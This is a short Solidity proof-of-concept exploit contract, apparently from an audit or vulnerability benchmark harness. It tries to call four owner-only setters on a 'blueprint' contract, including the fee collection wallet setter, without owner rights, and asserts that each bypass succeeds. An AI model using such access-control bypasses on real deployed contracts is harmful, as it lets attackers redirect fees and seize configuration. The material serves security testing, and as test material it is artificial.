// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_256_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Attempt to bypass onlyOwner on array/fee/NFT setters
        address[] memory wl = new address[](1);
        wl[0] = address(0xBEEF);

        bool ok1 = _bypass(
            "setWhitelistAddresses_noOwner",
            address(blueprint),
            abi.encodeWithSelector(blueprint.setWhitelistAddresses.selector, wl)
        );
        assertTrue(ok1, "setWhitelistAddresses bypass failed (onlyOwner present)");

        bool ok2 = _bypass(
            "setFeeCollectionWalletAddress_noOwner",
            address(blueprint),
            abi.encodeWithSelector(blueprint.setFeeCollectionWalletAddress.selector, address(0xCAFE))
        );
        assertTrue(ok2, "setFeeCollectionWalletAddress bypass failed (onlyOwner present)");

        bool ok3 = _bypass(
            "setNFTContractAddress_noOwner",
            address(blueprint),
            abi.encodeWithSelector(blueprint.setNFTContractAddress.selector, address(0xF00D))
        );
        assertTrue(ok3, "setNFTContractAddress bypass failed (onlyOwner present)");

        bool ok4 = _bypass(
            "removePaymentAddress_noOwner",
            address(blueprint),
            abi.encodeWithSelector(blueprint.removePaymentAddress.selector, address(mockToken))
        );
        assertTrue(ok4, "removePaymentAddress bypass failed (onlyOwner present)");
    }
}
